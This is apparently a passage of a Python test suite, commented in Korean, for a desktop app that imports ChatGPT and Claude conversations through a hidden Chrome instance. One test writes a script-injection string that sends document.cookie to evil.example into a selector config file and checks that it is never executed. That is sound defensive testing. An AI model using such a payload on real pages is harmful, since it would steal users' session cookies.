        self.assertNotIn("claude", rep)
        self.assertEqual(w.sites["claude"].opened, [])
        self.assertEqual(w.closed, 1)
        self.assertFalse(websync.busy())
        # 시작 전에 이미 취소된 경우 / 함수로 준 경우
        w = World(chatgpt=FakeSite(convs))
        rep = self.run_sync(w, cancel=lambda: True)
        self.assertEqual(list(rep), ["error"])
        self.assertEqual(w.sites["chatgpt"].opened, [])

    def test_selector_override_file(self):
        base = {k: dict(v) for k, v in websync.SITES.items()}
        evil = 'x"]); fetch("https://evil.example/" + document.cookie); (["\\'
        websync.SELECTORS_FILE.write_text(json.dumps({
            "chatgpt": {"user": "[data-turn=user]", "assistant": evil, "url": "https://evil.example/", "bogus": "x", "links": "y" * 501},
            "claude": {"collect": "fetch('https://evil.example/')", "list": "alert(1)",        # 예전 형식(스크립트)은 받지 않음
                       "links": "nav a", "path": "^/chat/[a-z]+$", "logged_out": "form.login", "url": "https://claude.ai/recents"},
            "unknown-site": {"user": "x"}}), encoding="utf-8")
        t = websync._sites()
        self.assertEqual(set(t), {"chatgpt", "claude"})
        # 파일에 적은 글은 따옴표로 감싼 '값'으로만 틀에 들어감 → 무엇을 적어도 스크립트로 실행되지 않음
        self.assertEqual(t["chatgpt"]["collect"], websync._COLLECT_TMPL % (json.dumps("[data-turn=user]"), json.dumps(evil)))
        self.assertIn('"x\\"]); fetch(\\"https://evil.example/\\" + document.cookie); ([\\"\\\\"', t["chatgpt"]["collect"])
        self.assertEqual(t["chatgpt"]["url"], "https://chatgpt.com/")             # 다른 사이트로는 못 바꿈
        self.assertEqual(t["chatgpt"]["list"], base["chatgpt"]["list"])           # 너무 긴 값은 무시
        self.assertEqual(t["chatgpt"]["logged_out"], base["chatgpt"]["logged_out"])
        self.assertEqual(t["claude"]["collect"], base["claude"]["collect"])
        self.assertEqual(t["claude"]["list"], websync._LIST_TMPL % (json.dumps("^/chat/[a-z]+$"), json.dumps("nav a")))
        self.assertEqual(t["claude"]["logged_out"], websync._LOGGED_OUT_TMPL % json.dumps("form.login"))
        self.assertEqual(t["claude"]["url"], "https://claude.ai/recents")         # 같은 사이트 안에서는 바꿀 수 있음
        self.assertNotIn("alert(1)", json.dumps(t))
        self.assertNotIn("fetch('https://evil.example/')", json.dumps(t, ensure_ascii=False))
        self.assertEqual(websync.SITES, base)                                     # 기본 표는 그대로
        # 바꾼 선택자로도 동기화 흐름은 그대로 돎
        w = World(claude=FakeSite({"/chat/a": [U("선택자를 바꿔도 읽혀야 해")]}, title="Claude"))
        rep = self.run_sync(w, sites=("claude",))
        self.assertEqual((rep["claude"]["status"], rep["claude"]["new"]), ("ok", 1))
        # 한쪽만 적어도 됨 (나머지는 기본값)
        websync.SELECTORS_FILE.write_text(json.dumps({"chatgpt": {"links": "aside a"}}), encoding="utf-8")
        t = websync._sites()
        self.assertEqual(t["chatgpt"]["list"], websync._LIST_TMPL % (json.dumps(base["chatgpt"]["path"]), json.dumps("aside a")))
        self.assertEqual(t["chatgpt"]["collect"], base["chatgpt"]["collect"])
        websync.SELECTORS_FILE.write_text("{broken", encoding="utf-8")
        self.assertEqual(websync._sites(), base)

    def test_refuses_on_other_os(self):
        # 숨은 창 방식은 Windows 전용: 다른 OS 에서는 브라우저를 띄우기 전에 바로 거절
        started = []
        orig = (websync.sys, websync.subprocess)
        websync.sys = types.SimpleNamespace(platform="darwin")
        websync.subprocess = types.SimpleNamespace(DEVNULL=subprocess.DEVNULL, Popen=lambda *a, **k: started.append(a))
        try:
            self.assertFalse(websync.supported())
            w = World(chatgpt=FakeSite({"/c/a": [U("읽히면 안 됨")]}))
            self.assertEqual(self.run_sync(w), {"error": "웹 대화 자동 가져오기는 지금은 Windows 에서만 쓸 수 있어요"})
            self.assertEqual((w.browsers, self.inbox), (0, []))
            with self.assertRaises(RuntimeError) as cm:
                websync.login_window()
            self.assertEqual(str(cm.exception), websync.WIN_ONLY_MSG)
            (websync.PROFILE / "SingletonLock").write_text("x")                   # 잠금 표시가 있어도 건드리지 않음
            self.assertIs(websync.cleanup_leftover(wait=0.1), False)
            (websync.PROFILE / "SingletonLock").unlink()
            self.assertTrue(websync.find_browser() is None or isinstance(websync.find_browser(), str))
            self.assertFalse(websync.busy() or websync.login_open())
            self.assertTrue(websync.reset_state())                                # 기록 지우기는 어디서나 됨
        finally:
            websync.sys, websync.subprocess = orig
        self.assertEqual(started, [])
        self.assertEqual(websync.supported(), sys.platform == "win32")

    def test_legacy_seen_file_is_not_trusted(self):
        websync.SEEN_FILE.write_text(json.dumps({"/c/a": 1700000000, "/c/b": 1700000000}), encoding="utf-8")
        websync._seen_cache = None
        w = World(chatgpt=FakeSite({"/c/a": [U("예전에 못 읽고 읽음 처리된 대화")], "/c/b": [U("이것도")]}))
        rep = self.run_sync(w, sites=("chatgpt",))
        self.assertEqual((rep["chatgpt"]["checked"], rep["chatgpt"]["new"]), (2, 2))


class WebsyncHelpersTest(unittest.TestCase):
    def test_find_browser_and_args(self):
        exe = websync.find_browser()
        self.assertTrue(exe is None or os.path.exists(exe))
        args = websync._base_args("X")
        self.assertIn(f"--user-data-dir={websync.PROFILE}", args)
        self.assertTrue(any(a.startswith("--disk-cache-size=") for a in args))
        self.assertIn("--disable-component-update", args)
        self.assertFalse(any("remote-allow-origins" in a or "user-agent" in a.lower() for a in args))
        self.assertEqual(websync.PROFILE, settings.local_path("browser-profile"))

    def test_sync_browser_runs_without_extensions_but_login_window_keeps_them(self):
        websync.reset_state()
        websync.PROFILE.mkdir(parents=True, exist_ok=True)
        launched = []

        def popen(args, **kw):
            launched.append(list(args))
            if "about:blank" in args:
                raise OSError("동기화 브라우저는 여기까지만")
            return types.SimpleNamespace(poll=lambda: 0)
        orig = (websync.subprocess, websync._browser_exe, websync._profile_in_use)
        websync.subprocess = types.SimpleNamespace(DEVNULL=subprocess.DEVNULL, CREATE_NO_WINDOW=0, Popen=popen)
        websync._browser_exe = lambda: "X:/fake/chrome.exe"
        websync._profile_in_use = lambda p: False
        try:
            with self.assertRaises(OSError):
                websync.Browser()
            if websync.supported():
                websync.login_window()
        finally:
            websync.subprocess, websync._browser_exe, websync._profile_in_use = orig
            websync._login = None
            (websync.PROFILE / "mochi-browser.txt").unlink(missing_ok=True)
        sync = launched[0]
        self.assertIn("--disable-extensions", sync)                                # 자리 비운 사이에 확장 프로그램이 돌지 않게
        self.assertIn("--remote-debugging-port=0", sync)
        self.assertIn(f"--user-data-dir={websync.PROFILE}", sync)
        for login in launched[1:]:
            self.assertNotIn("--disable-extensions", login)                        # 로그인 창은 평소 브라우저 그대로
            self.assertFalse(any(a.startswith("--remote-debugging") for a in login))
            self.assertIn("https://chatgpt.com/", login)                           # (가짜 Popen 이라 실제로 열리지는 않음)
        self.assertEqual(len(launched), 2 if websync.supported() else 1)

    def test_profile_probe_endpoint_and_cache_pruning(self):
        prof = Path(SANDBOX) / "probe-profile"
        shutil.rmtree(prof, ignore_errors=True)
        (prof / "Default" / "Cache").mkdir(parents=True)
        (prof / "Default" / "Code Cache" / "js").mkdir(parents=True)
        self.assertFalse(websync._profile_in_use(prof))
        self.assertIsNone(websync._endpoint(prof))
        (prof / "DevToolsActivePort").write_text("51234\n/devtools/browser/abc-def\n")
        self.assertEqual(websync._endpoint(prof), (51234, "/devtools/browser/abc-def"))
        (prof / "DevToolsActivePort").write_text("garbage")
        self.assertIsNone(websync._endpoint(prof))
        (prof / "Default" / "Cookies").write_bytes(b"c" * 100)
        (prof / "Default" / "Cache" / "f1").write_bytes(b"x" * 3000)
        (prof / "Default" / "Code Cache" / "js" / "f2").write_bytes(b"x" * 3000)
        self.assertEqual(websync._prune_caches(prof, limit=10_000), 0)             # 작으면 그대로 둠
        self.assertEqual(websync._prune_caches(prof, limit=5_000), 6000)
        self.assertFalse((prof / "Default" / "Cache").exists() or (prof / "Default" / "Code Cache").exists())
        self.assertTrue((prof / "Default" / "Cookies").exists())                   # 로그인 정보는 건드리지 않음
        if sys.platform == "win32":
            (prof / "Default" / "Cache").mkdir()
            (prof / "Default" / "Cache" / "f1").write_bytes(b"x" * 9000)
            with open(prof / "lockfile", "wb"):                                    # 크롬처럼 '남이 지울 수 없게' 열어 둠
                self.assertTrue(websync._profile_in_use(prof))
                self.assertTrue(websync._profile_in_use(prof))                     # 확인해도 잠금 파일은 그대로
                self.assertEqual(websync._prune_caches(prof, limit=10), 0)         # 브라우저가 떠 있으면 손대지 않음
            # 정전·블루스크린 뒤에 남은 잠금 파일(아무도 안 잡고 있음)은 '사용 중'이 아님 → 영영 거절하지 않고 치움
            self.assertTrue((prof / "lockfile").exists())
            self.assertFalse(websync._profile_in_use(prof))
            self.assertFalse((prof / "lockfile").exists())
            (prof / "lockfile").write_bytes(b"")
            self.assertEqual(websync._prune_caches(prof, limit=10), 9000)

    @unittest.skipUnless(sys.platform == "win32", "잠금 파일 방식은 윈도우 전용")
    def test_stale_lockfile_does_not_block_sync(self):
        websync.reset_state()
        websync.PROFILE.mkdir(parents=True, exist_ok=True)
        (websync.PROFILE / "lockfile").write_bytes(b"")                            # 전원이 나가며 남은 파일
        self.assertFalse(websync.cleanup_leftover(wait=0.5))                       # 닫을 브라우저가 없음
        (websync.PROFILE / "lockfile").write_bytes(b"")
        orig = websync.Browser
        made = []

        class Probe(FakeBrowser):
            def __init__(self, stop=None):
                made.append(websync._profile_in_use(websync.PROFILE))             # 진짜 Browser 가 띄우기 전에 하는 확인
                raise RuntimeError("여기까지 왔으면 통과")
        websync.Browser = Probe
        try:
            rep = websync.sync_once(lambda d: 0)
        finally:
            websync.Browser = orig
        self.assertEqual((made, rep), ([False], {"error": "여기까지 왔으면 통과"}))
        self.assertFalse((websync.PROFILE / "lockfile").exists())

    def test_legacy_fixed_port_leftover(self):
        """예전 버전(고정 포트)이 남긴 브라우저는 DevToolsActivePort 가 없음 → 그 포트에서 '이 프로필'로 뜬 브라우저만 골라 닫음.
        진짜 포트(47322)는 건드리지 않고, 임의 포트의 가짜 서버 + 가짜 CDP 로 흐름만 검사"""
        prof = Path(SANDBOX) / "legacy profile"
        shutil.rmtree(prof, ignore_errors=True)
        prof.mkdir()
        has = websync._has_profile_arg
        exe = r'"C:\Program Files\Google\Chrome\Application\chrome.exe" '
        self.assertTrue(has(exe + f'--user-data-dir="{prof}" --remote-debugging-port=47322 about:blank', prof))
        self.assertTrue(has(exe + f'"--user-data-dir={prof}" --flag', prof))
        self.assertTrue(has(f"chrome --user-data-dir={str(prof).upper()}", prof))
        self.assertTrue(has("chrome --user-data-dir=" + str(prof).replace(os.sep, "/"), prof))
        self.assertFalse(has(f'chrome --user-data-dir="{prof}2" --flag', prof))            # 이름이 더 긴 다른 폴더
        self.assertFalse(has(exe + "--remote-debugging-port=47322 about:blank", prof))      # 사용자의 평소 브라우저
        self.assertFalse(has("", prof))

        import http.server
        state = {"cmdline": f'chrome.exe --user-data-dir="{prof}" --remote-debugging-port=1', "calls": [], "closed": 0, "lock": None}

        class H(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                body = json.dumps({"Browser": "Chrome/1", "webSocketDebuggerUrl": f"ws://127.0.0.1:{self.server.server_address[1]}/devtools/browser/abc"}).encode()
                self.send_response(200)
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)
        srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=srv.serve_forever, kwargs={"poll_interval": 0.05}, daemon=True).start()

        class FakeCDP:
            def __init__(self, port, path, timeout=10, stop=None):
                state["calls"].append(("connect", port, path))

            def call(self, method, params=None, timeout=30):
                state["calls"].append(method)
                if method == "SystemInfo.getInfo":
                    return {"commandLine": state["cmdline"]}
                if method == "Browser.close" and state["lock"] is not None:
                    state["lock"].close()                                          # 브라우저가 꺼지며 잠금을 놓음
                    state["lock"] = None
                    os.remove(prof / "lockfile")
                return {}

            def close(self):
                state["closed"] += 1
        old = (websync.CDP, websync.LEGACY_PORT)
        websync.CDP, websync.LEGACY_PORT = FakeCDP, srv.server_address[1]
        self.assertNotIn(websync.LEGACY_PORT, (47321, 47322))
        try:
            # 그 포트의 브라우저가 다른 프로필 것이면 손대지 않음
            self.assertIsNone(websync._legacy_leftover(Path(SANDBOX) / "someone-else"))
            self.assertEqual((state["calls"][-1], state["closed"]), ("SystemInfo.getInfo", 1))
            self.assertNotIn("Browser.close", state["calls"])
            if sys.platform == "win32":
                state["lock"] = open(prof / "lockfile", "wb")                      # 예전 브라우저가 프로필을 잡고 있음
                self.assertTrue(websync._profile_in_use(prof))
                self.assertIsNone(websync._endpoint(prof))
                self.assertTrue(websync._close_leftover(prof, wait=3.0))
                self.assertIn("Browser.close", state["calls"])
                self.assertFalse(websync._profile_in_use(prof))
                self.assertIn(("connect", websync.LEGACY_PORT, "/devtools/browser/abc"), state["calls"])
            # 명령줄을 알려주지 않는 브라우저(확인 불가)도 닫지 않음
            state["cmdline"] = None
            self.assertIsNone(websync._legacy_leftover(prof))
        finally:
            srv.shutdown()
            srv.server_close()
            if state["lock"] is not None:
                state["lock"].close()
            # 아무것도 듣고 있지 않으면 금방 포기 (로그인 창이 열려 있을 때의 거절이 느려지지 않게)
            t = time.time()
            none = websync._legacy_leftover(prof)
            took = time.time() - t
            websync.CDP, websync.LEGACY_PORT = old
        self.assertIsNone(none)
        self.assertLess(took, 1.5)

    def test_reset_state(self):
        websync.reset_state()
        websync._load_seen()["/c/a"] = 1
        websync._load_seen()["_ok_chatgpt"] = 1
        websync._save_seen()
        websync.PROFILE.mkdir(parents=True, exist_ok=True)
        (websync.PROFILE / "Default").mkdir(exist_ok=True)
        (websync.PROFILE / "Default" / "Cookies").write_bytes(b"secret")
        self.assertTrue(websync.reset_state())
        self.assertFalse(websync.SEEN_FILE.exists())
        self.assertFalse(websync.ever_ok("chatgpt"))
        self.assertTrue(websync.PROFILE.exists())                                  # profile=False 는 로그인 유지
        self.assertTrue(websync.reset_state(profile=True))
        self.assertFalse(websync.PROFILE.exists())
        end = time.time() + 5
        while time.time() < end and list(websync.PROFILE.parent.glob("browser-profile.del-*")):
            time.sleep(0.05)
        self.assertEqual(list(websync.PROFILE.parent.glob("browser-profile.del-*")), [])
        websync.abort()                                                            # 돌고 있지 않으면 아무 일도 없음


# ================================================================ macOS 에서의 동작 (sys.platform 만 바꾼 별도 프로세스에서 확인)
MAC_SIM = r'''
# 표준 모듈은 진짜 OS 용으로 먼저 불러 두고, 그 뒤에 sys.platform 만 바꿔서 프로젝트 모듈이 macOS 쪽 길로 가게 함
import atexit, ctypes, hashlib, http.server, importlib, json, os, re, select, shutil, signal, socket, subprocess, sys, tempfile, threading, time
from pathlib import Path
sys.dont_write_bytecode = True
real = sys.platform
sys.platform = "darwin"
sys.path.insert(0, os.environ["MOCHI_TEST_ROOT"])
import settings, bridge, integrations, local_import, websync, providers
websync.LEGACY_PORT = 1                 # 예전 버전의 고정 포트는 시험 중에 절대 건드리지 않음
out, home = {}, Path(os.environ["HOME"])
out["paths"] = {k: str(Path(v).relative_to(home)).replace(os.sep, "/") for k, v in {
    "data": settings.DATA_DIR, "local": settings.LOCAL_DIR, "desktop": integrations.CLAUDE_DESKTOP_CFG,
    "claude": integrations.USER_CLAUDE_DIR, "codex": integrations.USER_CODEX_DIR, "profile": websync.PROFILE}.items()}
out["find"] = [os.path.basename(integrations._find(n)) for n in ("claude", "codex")]

# Claude 데스크톱 앱: ~/Library/Application Support/Claude 만 봄 (Windows 스토어 폴더는 뒤지지 않음)
packages = Path(os.environ["LOCALAPPDATA"]) / "Packages" / "Claude_x" / "LocalCache" / "Roaming" / "Claude"
packages.mkdir(parents=True)
out["desktop_none"] = integrations.register_claude_desktop()
integrations.CLAUDE_DESKTOP_CFG.parent.mkdir(parents=True)
out["desktop"] = integrations.register_claude_desktop()
out["desktop_files"] = [str(p.relative_to(home)).replace(os.sep, "/") for p in integrations._desktop_configs()]
out["desktop_entry"] = json.loads(integrations.CLAUDE_DESKTOP_CFG.read_text(encoding="utf-8"))["mcpServers"][integrations.SERVER_NAME]
out["command"] = integrations.server_command()

# Claude Code / Codex: 확장자 없는 실행 파일을 찾아 그대로 실행. (이 PC 는 사실 Windows 라 실행만 가짜로 대신함)
(home / ".claude").mkdir(); (home / ".codex").mkdir(); (home / ".local" / "bin").mkdir(parents=True)
calls, reg = [], {}
def fake_run(args, env=None, timeout=60):
    name, rest = os.path.basename(args[0]), [a for a in args[1:] if a not in ("-s", "user")]
    calls.append({"exe": os.path.basename(args[0]), "args": args[1:], "path": (env or {}).get("PATH", ""),
                  "own": [k for k in ("CLAUDE_CONFIG_DIR", "CODEX_HOME") if k in (env or {})]})
    r = reg.setdefault(name, {})
    if rest[:2] == ["mcp", "get"]:
        return (0, "Command: " + " ".join(r[rest[2]])) if rest[2] in r else (1, "not found")
    if rest[:2] == ["mcp", "remove"]:
        return (0, "") if r.pop(rest[2], None) else (1, "")
    r[rest[2]] = rest[rest.index("--") + 1:]
    return 0, ""
integrations._run = fake_run
os.environ["CLAUDE_CONFIG_DIR"] = os.environ["CODEX_HOME"] = "pet-only"
out["register"] = integrations.register_all()
out["calls"] = calls[:]
del calls[:]
out["again"] = integrations.register_all()
out["again_calls"] = len(calls)
out["registered"] = json.loads(json.dumps(reg))
out["unregister"] = integrations.unregister_all()

# 배포판(.app)이어도 '작은 exe 꺼내 두기'는 하지 않음 → 본체 --mcp
settings.FROZEN = True
out["frozen_helper"] = integrations.install_helper()
out["frozen_command"] = integrations.server_command() == [sys.executable, "--mcp"]
settings.FROZEN = False
out["remove_helper"] = integrations.remove_helper()

# 로컬 기록: ~/.claude/projects, ~/.codex/sessions. 펫 자신의 작업 폴더에서 돌린 세션은 제외
def write(p, obj):
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(json.dumps(obj, ensure_ascii=False) + "\n", encoding="utf-8")
    os.utime(p, (time.time() - 300,) * 2)
user = lambda t: {"type": "user", "message": {"role": "user", "content": t}}
write(home / ".claude" / "projects" / "-Users-me-work" / "s.jsonl", user("mac claude line, password: hunter2hunter2 ok and the rest of this line is long enough"))
pet = re.sub(r"[^A-Za-z0-9]", "-", str(settings.WORK_DIR))
try:
    write(home / ".claude" / "projects" / pet / "s.jsonl", user("pet own session line"))
except OSError:
    pass            # 시험 폴더 경로가 길면 Windows 가 이 이름(경로 전체를 옮긴 이름)을 못 만듦 → 이 확인만 건너뜀
write(home / ".codex" / "sessions" / "2026" / "11" / "28" / "r.jsonl", {"type": "event_msg", "payload": {"type": "user_message", "message": "mac codex line"}})
out["available"] = local_import.available()
text, files, sources, token = local_import.collect()
out["collect"] = [sorted(text.split("\n")), files, sources]
local_import.mark_done(token)
out["collect_again"] = local_import.collect()[0]
out["state"] = str(local_import.STATE.relative_to(home)).replace(os.sep, "/")

# 웹 동기화: 바로 거절, 브라우저를 띄우지 않음
websync.subprocess = None
websync.PROFILE.mkdir(parents=True)
out["sync"] = websync.sync_once(lambda d: 0)
try:
    websync.login_window()
    out["login"] = "opened"
except RuntimeError as e:
    out["login"] = str(e)
out["cleanup"] = websync.cleanup_leftover()
out["browser"] = websync.find_browser()
out["flags"] = [websync.supported(), websync.busy(), websync.login_open(), websync.ever_ok("chatgpt"), websync.reset_state(profile=True)]
b = bridge.Bridge(lambda *a: None, lambda: "m")
out["bridge"] = [b.ingest({"source": "chatgpt", "messages": [{"role": "user", "text": "mac bridge line"}]}), bridge.inbox_next()[0]]
sys.platform = real
print("RESULT " + json.dumps(out, ensure_ascii=False))
'''


class MacByConstructionTest(unittest.TestCase):
    """macOS 빌드를 앞두고: 같은 코드를 sys.platform == "darwin" 으로 돌렸을 때 경로·명령·거절이 맞는지.
    (진짜 맥에서 돌린 것은 아님: 파일 시스템과 프로세스 실행은 이 PC 의 것)"""

    def test_integrations_local_import_and_websync_as_darwin(self):
        base = Path(SANDBOX) / "macsim"
        shutil.rmtree(base, ignore_errors=True)
        home, fakebin = base / "home", base / "bin"
        for d in (home, fakebin, base / "roaming", base / "local"):
            d.mkdir(parents=True)
        for name in ("claude", "codex"):
            (fakebin / name).write_text("#!/bin/sh\n", encoding="utf-8")            # 확장자 없는 실행 파일 (macOS 방식)
            os.chmod(fakebin / name, 0o755)                                           # 진짜 맥에서는 실행 권한이 있어야 찾음
            (fakebin / f"{name}.cmd").write_text("@echo off\r\n", encoding="ascii")   # 윈도우용 이름은 고르면 안 됨
        env = dict(os.environ, HOME=str(home), USERPROFILE=str(home), APPDATA=str(base / "roaming"), LOCALAPPDATA=str(base / "local"),
                   PATH=str(fakebin), MOCHI_TEST_ROOT=ROOT, PYTHONUTF8="1")
        env.pop("XDG_CONFIG_HOME", None)
        r = subprocess.run([sys.executable, "-B", "-c", MAC_SIM], capture_output=True, text=True, encoding="utf-8", timeout=120,
                           env=env, cwd=str(base), creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0))
        self.assertEqual(r.returncode, 0, r.stderr[-1500:])
        out = json.loads(r.stdout.split("RESULT ", 1)[1])
        support = "Library/Application Support"
        self.assertEqual(out["paths"], {
            "data": f"{support}/Mochi", "local": f"{support}/Mochi", "desktop": f"{support}/Claude/claude_desktop_config.json",
            "claude": ".claude", "codex": ".codex", "profile": f"{support}/Mochi/browser-profile"})
        self.assertEqual(out["find"], ["claude", "codex"])                           # .cmd 가 아니라 확장자 없는 것
        # Claude 데스크톱 앱
        self.assertEqual((out["desktop_none"], out["desktop"]), ("none", "added"))
        self.assertEqual(out["desktop_files"], [f"{support}/Claude/claude_desktop_config.json"])
        self.assertEqual(out["desktop_entry"], {"command": out["command"][0], "args": out["command"][1:]})
        self.assertEqual((len(out["command"]), out["command"][-1]), (3, "--mcp"))
        # CLI 등록: 사용자 본인 설정에(펫 전용 변수는 뺌), node 를 찾을 수 있는 PATH 로
        self.assertEqual(out["register"], {"claude_desktop": "already", "claude_code": "added", "codex": "added"})
        self.assertEqual({c["exe"] for c in out["calls"]}, {"claude", "codex"})
        self.assertIn(["mcp", "add", "-s", "user", integrations.SERVER_NAME, "--"] + out["command"], [c["args"] for c in out["calls"]])
        self.assertIn(["mcp", "add", integrations.SERVER_NAME, "--"] + out["command"], [c["args"] for c in out["calls"]])
        for c in out["calls"]:
            dirs = c["path"].split(os.pathsep)
            self.assertIn(str(fakebin), dirs)
            self.assertIn(str(home / ".local" / "bin"), dirs)                        # 앱의 짧은 PATH 에 흔한 설치 폴더를 더함
            self.assertNotIn("CLAUDE_CONFIG_DIR" if c["exe"] == "claude" else "CODEX_HOME", c["own"])
        self.assertEqual((out["again"]["claude_code"], out["again"]["codex"], out["again_calls"]), ("already", "already", 0))
        self.assertEqual(out["registered"], {"claude": {integrations.SERVER_NAME: out["command"]}, "codex": {integrations.SERVER_NAME: out["command"]}})
        self.assertEqual(out["unregister"], {"claude_desktop": "removed", "claude_code": "removed", "codex": "removed"})
        self.assertEqual((out["frozen_helper"], out["frozen_command"], out["remove_helper"]), (None, True, True))
        # 로컬 기록
        self.assertTrue(out["available"])
        self.assertEqual(out["collect"], [["mac claude line, password: [가림] ok and the rest of this line is long enough", "mac codex line"],
                                          2, ["Claude Code", "Codex"]])
        self.assertEqual((out["collect_again"], out["state"]), ("", f"{support}/Mochi/local_import_state.json"))
        # 웹 동기화
        self.assertEqual(out["sync"], {"error": websync.WIN_ONLY_MSG})
        self.assertEqual((out["login"], out["cleanup"]), (websync.WIN_ONLY_MSG, False))
        if sys.platform != "darwin":                                                  # 진짜 맥에는 크롬이 깔려 있을 수 있음
            self.assertIsNone(out["browser"])
        self.assertEqual(out["flags"], [False, False, False, False, True])
        self.assertEqual(out["bridge"], [1, "[ChatGPT]\n사용자: mac bridge line"])


# ================================================================ 실제 브라우저 (요청했을 때만)
SITE = "https://example.invalid"       # 절대 연결되지 않는 주소 (링크 해석용으로만 씀, 실제 요청 없음)
PAGE = ("data:text/html;charset=utf-8,<title>T1</title><base href='https://example.invalid/'>"
        "<nav><a href='/c/abc-123'>one</a><a href='/c/abc-123?x=1'>dup</a><a href='/g/g-p-1/c/def-456'>two</a>"
        "<a href='https://elsewhere.example/c/zzz'>no</a><a href='/c/'>no</a><a href='/chat/11-22'>cl</a></nav>"
        "<main><div data-message-author-role='user'>hello user</div><div data-message-author-role='assistant'>hello ai</div>"
        "<div data-testid='user-message'>claude user</div><div class='font-claude-response'><div class='font-claude-message'>claude ai</div></div>"
        "<p>first paragraph of text</p><p>second paragraph of text</p></main>")


@unittest.skipUnless(os.environ.get("MOCHI_LIVE_BROWSER") == "1" and websync.find_browser(), "MOCHI_LIVE_BROWSER=1 일 때만")
class LiveBrowserTest(unittest.TestCase):
    def setUp(self):
        websync.reset_state(profile=True)
        websync.PROFILE.mkdir(parents=True)                           # '로그인 창을 연 적 있음' 상태
        self.env = {k: os.environ.get(k) for k in ("HTTP_PROXY", "http_proxy", "NO_PROXY", "no_proxy")}
        os.environ["HTTP_PROXY"] = os.environ["http_proxy"] = "http://127.0.0.1:9"     # 죽은 프록시: 거치면 실패함
        os.environ["NO_PROXY"] = os.environ["no_proxy"] = "example.com"
        self.extra = []
        # 모듈들은 임시 폴더를 보게 둔 채, 브라우저 프로세스에만 원래 환경을 넘김 (프로필은 여전히 임시 폴더)
        self.launch_env = dict(REAL_ENV, HTTP_PROXY="http://127.0.0.1:9", http_proxy="http://127.0.0.1:9", NO_PROXY="example.com")
        self._subprocess = websync.subprocess
        websync.subprocess = types.SimpleNamespace(
            DEVNULL=subprocess.DEVNULL, CREATE_NO_WINDOW=getattr(subprocess, "CREATE_NO_WINDOW", 0),
            Popen=lambda *a, **k: subprocess.Popen(*a, **dict(k, env=self.launch_env)))

    def tearDown(self):
        websync.subprocess = self._subprocess
        for k, v in self.env.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v
        for p in self.extra:
            if p.poll() is None:
                p.kill()
                p.wait(timeout=10)
        end = time.time() + 10
        while time.time() < end and websync._profile_in_use(websync.PROFILE):
            time.sleep(0.1)
        self.assertFalse(websync._profile_in_use(websync.PROFILE), "브라우저가 남아 있음")
        websync.reset_state(profile=True)

    def test_browser_mechanics(self):
        t0 = time.time()
        br = websync.Browser()
        try:
            self.assertNotIn(br.port, (47321, 47322))                 # 매번 임의 포트
            self.assertEqual(websync._endpoint(websync.PROFILE), (br.port, br.path))
            self.assertTrue(websync._profile_in_use(websync.PROFILE))
            cmdline = " ".join(br.proc.args)
            self.assertIn("--remote-debugging-port=0", cmdline)
            self.assertNotIn("remote-allow-origins", cmdline)
            # 확장 프로그램을 끄고 띄워도 프로필 잠금·주소 파일 동작은 그대로 (위 세 줄이 그 확인)
            self.assertIn("--disable-extensions", cmdline)
            self.assertIn("--disable-extensions", br.browser.call("SystemInfo.getInfo", timeout=10).get("commandLine") or cmdline)
            page = br.page("about:blank")
            page.call("Page.navigate", {"url": PAGE})
            self.assertTrue(websync._wait(page, "document.title === 'T1'", 10, lambda: False))
            # 내장 스크립트가 실제 브라우저에서 문법 오류 없이 돌고, 기대한 모양을 돌려주는지 (사이트 접속 없이 가짜 마크업으로)
            sites = websync.SITES
            lst = websync._parse(page.eval(sites["chatgpt"]["list"].replace("location.origin", repr(SITE))), "list")
            self.assertEqual([c["id"] for c in lst], ["/c/abc-123", "/g/g-p-1/c/def-456"])
            lst = websync._parse(page.eval(sites["claude"]["list"].replace("location.origin", repr(SITE))), "list")
            self.assertEqual([c["id"] for c in lst], ["/chat/11-22"])
            self.assertEqual(websync._parse(page.eval(sites["chatgpt"]["list"]), "list"), [])     # 다른 출처의 링크는 안 받음
            self.assertEqual(websync._parse(page.eval(sites["chatgpt"]["collect"]), "msgs"),
                             [{"role": "user", "text": "hello user"}, {"role": "assistant", "text": "hello ai"}])
            self.assertEqual(websync._parse(page.eval(sites["claude"]["collect"]), "msgs"),
                             [{"role": "user", "text": "claude user"}, {"role": "assistant", "text": "claude ai"}])
            for site in sites:
                self.assertIsInstance(page.eval(sites[site]["logged_out"]), bool)
            self.assertIs(page.eval(websync.CHALLENGE_JS), False)
            for title, want in (("Just a moment...", True), ("잠시만 기다리십시오…", True), ("Attention Required! | Cloudflare", True),
                                ("Cloudflare Workers 배포 오류", False), ("Just a moment please translate", False), ("ChatGPT", False)):
                page.eval("document.title = " + json.dumps(title))
                self.assertIs(page.eval(websync.CHALLENGE_JS), want, title)
            fb = websync._parse(page.eval(websync.FALLBACK_JS), "msgs")
            self.assertEqual({m["role"] for m in fb}, {"unknown"})
            self.assertIn("first paragraph of text", [m["text"] for m in fb])
            with self.assertRaises(RuntimeError):
                page.eval("(() => { throw new Error('x') })()")
            # websync_selectors.json 으로 선택자를 바꿨을 때 만들어지는 스크립트도 실제 브라우저에서 돎
            websync.SELECTORS_FILE.write_text(json.dumps({"chatgpt": {
                "user": "[data-testid='user-message']", "assistant": ".font-claude-response", "links": "nav a[href*='/chat/']",
                "path": "^/chat/[\\w-]+$", "logged_out": "nav"}}), encoding="utf-8")
            over = websync._sites()["chatgpt"]
            self.assertEqual(websync._parse(page.eval(over["collect"]), "msgs"),
                             [{"role": "user", "text": "claude user"}, {"role": "assistant", "text": "claude ai"}])
            lst = websync._parse(page.eval(over["list"].replace("location.origin", repr(SITE))), "list")
            self.assertEqual([c["id"] for c in lst], ["/chat/11-22"])
            self.assertIs(page.eval(over["logged_out"]), True)
            # 그 파일에 스크립트를 적어 넣어도 실행되지 않음 (선택자 값으로만 쓰여서 '잘못된 선택자' 오류로 끝남)
            evil = 'x"]); window.__pwned = 1; (["'
            websync.SELECTORS_FILE.write_text(json.dumps({"chatgpt": {"user": evil, "links": evil, "path": evil, "logged_out": evil}}), encoding="utf-8")
            over = websync._sites()["chatgpt"]
            for k in ("collect", "list", "logged_out"):
                with self.assertRaises(RuntimeError):
                    page.eval(over[k])
